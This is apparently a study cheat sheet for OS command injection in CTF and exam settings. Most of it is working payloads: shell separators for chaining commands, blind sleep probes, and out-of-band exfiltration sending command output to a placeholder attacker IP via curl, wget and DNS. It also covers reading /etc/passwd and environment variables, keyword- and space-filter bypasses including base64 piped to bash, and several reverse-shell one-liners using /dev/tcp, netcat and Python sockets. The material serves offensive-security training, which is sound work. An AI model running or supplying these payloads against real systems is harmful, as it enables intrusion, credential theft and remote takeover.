# OS Command Injection — Cheat Sheet

> When app input reaches a shell (ping tools, converters, PDF/image processors,
> `system()`, `exec()`, backticks, `Runtime.exec`, `os.system`, `subprocess shell=True`).
> Goal in a CTF: run `cat flag` / find the flag file.

## 1. Injection characters (chain your command onto theirs)

Put these before/around your command so the shell runs it too:

| Char | Meaning | Example (target runs `ping <input>`) |
|------|---------|--------------------------------------|
| `;`  | run next command (Linux) | `127.0.0.1; id` |
| `&&` | run next **if first succeeds** | `127.0.0.1 && id` |
| `\|\|` | run next **if first fails** | `x \|\| id` (give bad first arg) |
| `\|`  | pipe — also just chains | `127.0.0.1 \| id` |
| `&`  | background first, run next | `127.0.0.1 & id` |
| `` `cmd` `` | backticks — command substitution | `` `id` `` |
| `$(cmd)` | command substitution (preferred) | `$(id)` |
| `%0a` / `\n` | newline = command separator | `127.0.0.1%0aid` |
| `%0d` | carriage return | |
| `#` | comment out the rest of their command | `127.0.0.1; id #` |

**Windows:** `&`, `&&`, `|`, `||` work; `;` does **not**. Use `&` to chain.

> Tip: if input is inside quotes in the command, break out first:
> `"; id #`  or  `'; id #`  or  `") ; id #`.

## 2. Detect it (is injection happening?)

Non-destructive probes — look for the *effect*:
```bash
; whoami            # echoes a username if it ran
; id
& ping -c 4 127.0.0.1   # Linux: 4 pings = ~4s delay
& ping -n 4 127.0.0.1   # Windows
```
**Time-based (blind — no output shown):** if it sleeps, injection works.
```bash
; sleep 5
& ping -c 5 127.0.0.1
$(sleep 5)
`sleep 5`
|| sleep 5 ||
```

## 3. Blind injection — getting output when you can't see it

You injected, it ran, but you see nothing. Options:

**A. Write output to a web-readable file**, then browse to it:
```bash
; id > /var/www/html/out.txt        # then visit http://site/out.txt
; whoami > out.txt                   # if CWD is web root
```

**B. Out-of-band (OOB) exfil via DNS/HTTP** (use your listener / Burp Collaborator / interactsh):
```bash
; curl http://<YOUR_IP>/$(whoami)
; wget http://<YOUR_IP>/?d=$(id|base64)
; nslookup $(whoami).<YOUR_DNS>
```

**C. Time-based boolean oracle** (exfil char by char when nothing else works):
```bash
; if [ $(whoami|cut -c1) = r ]; then sleep 5; fi
```

## 4. Find & read the flag

```bash
; ls -la
; pwd
; cat flag.txt
; find / -name "flag*" 2>/dev/null
; find / -name "*.txt" -mtime -2 2>/dev/null
; grep -rl "flag{" / 2>/dev/null
; cat /etc/passwd            # classic proof-of-read
; env                        # flags are sometimes in env vars
```

## 5. Filter / blacklist bypasses

When spaces, slashes, or keywords are filtered:

**Spaces blocked** → use `$IFS`, `${IFS}`, `<`, `{,}`, or a tab:
```bash
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
```

**Keyword blocked** (e.g. `cat`, `flag`) → break it up:
```bash
c""at /et""c/pass""wd         # empty quotes vanish
c\at /etc/passwd              # backslash
ca$@t /etc/passwd             # $@ expands to nothing
/bin/c?t /etc/passwd          # ? wildcard (one char)
/bin/c[a]t /etc/passwd        # char class
who$()ami                     # $() empty substitution
rev <<< "tac" ...             # or reverse tricks
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash   # base64 the whole command
```

**Slashes blocked** → `${HOME}`, build from vars, or `cd` first:
```bash
cat ${HOME}/../../etc/passwd
```

**Only one command allowed / args stripped** → command substitution in-place:
```bash
ping -c 1 $(whoami).<YOUR_DNS>
```

## 6. Reverse shells (Linux) — upgrade to interactive

Set up a listener first: `nc -lvnp 4444`

```bash
bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1
# URL-encode it when injecting via a param; wrap to force bash:
bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'

nc <YOUR_IP> 4444 -e /bin/bash
nc -e /bin/sh <YOUR_IP> 4444
mkfifo /tmp/f;nc <YOUR_IP> 4444 </tmp/f|/bin/sh>/tmp/f 2>&1;rm /tmp/f   # if nc has no -e

python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<YOUR_IP>",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh"])'
```
Stabilise once connected:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'   # then Ctrl-Z, stty raw -echo, fg
```

## 7. Exam checklist
- [ ] Try each separator: `;  &&  |  &  $( )  `` ` ``  %0a`
- [ ] Need to break out of quotes? try `"` and `'` and `)` first.
- [ ] No output? → time test (`sleep`/`ping`) to confirm blind, then write-to-file or OOB.
- [ ] Filtered? → `${IFS}` for spaces, `c""at` / wildcards for keywords, base64 the whole thing.
- [ ] Windows target? → `&` not `;`, `ping -n`, `dir`, `type file`.
- [ ] Found a shell? `find / -name flag*`, check `pwd`, `ls`, env vars.

> Deep dive: PayloadsAllTheThings → *Command Injection* (not cloned here; same repo as the
> SQLi reference). Related: [SQL injection](sql-injection.md), [Information leakage](information-leakage.md).
